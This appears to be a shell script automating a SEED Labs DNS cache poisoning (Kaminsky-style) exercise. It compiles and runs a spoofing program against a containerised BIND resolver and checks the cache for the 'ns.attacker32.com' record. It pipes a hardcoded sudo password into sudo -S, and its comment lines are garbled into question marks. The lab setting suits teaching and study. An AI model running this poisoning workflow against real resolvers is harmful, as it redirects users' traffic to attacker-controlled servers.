#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
cd /home/seed/lab13/remote/volumes || exit 1
sed -i 's/#define SPOOF_PER_REQUEST  300/#define SPOOF_PER_REQUEST  50/' attack.c
grep -n "SPOOF_PER_REQUEST" attack.c | head -2
gcc -O2 -o attack attack.c || exit 1
IFACE=$(ip -br addr | awk '/10\.9\.0\.1\//{print $1; exit}')
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null

echo "=== ???? BIND ??????"
c local-dns-server-10.9.0.53 pkill tcpdump 2>/dev/null
printf 'dees\n' | $D docker exec -d local-dns-server-10.9.0.53 tcpdump -i eth0 -n -c 200 -w /tmp/q2.pcap 'udp and src port 33333'
sleep 1
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 8 ./attack $IFACE
sleep 6
c local-dns-server-10.9.0.53 pkill -INT tcpdump
sleep 1
echo "????? 3:"
c local-dns-server-10.9.0.53 tcpdump -r /tmp/q2.pcap -nn 2>&1 | awk '{print $5}' | sort | uniq -c | sort -rn | head -3

echo "=== ??? 60 ?"
c local-dns-server-10.9.0.53 rndc flush
c user-10.9.0.5 dig example.com NS +short > /dev/null
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker timeout 60 ./attack $IFACE
for i in $(seq 1 6); do
  sleep 10
  c local-dns-server-10.9.0.53 rndc dumpdb -cache > /dev/null 2>&1
  n=$(c local-dns-server-10.9.0.53 grep -c "ns.attacker32.com" /var/cache/bind/dump.db)
  echo "t=${i}0s hits=$n"
  [ "$n" != "0" ] && break
done
c seed-attacker pkill -f attack 2>/dev/null
echo "--- ??"
c user-10.9.0.5 dig www.example.com +short
c user-10.9.0.5 dig abcde.example.com +short
echo "=== DONE"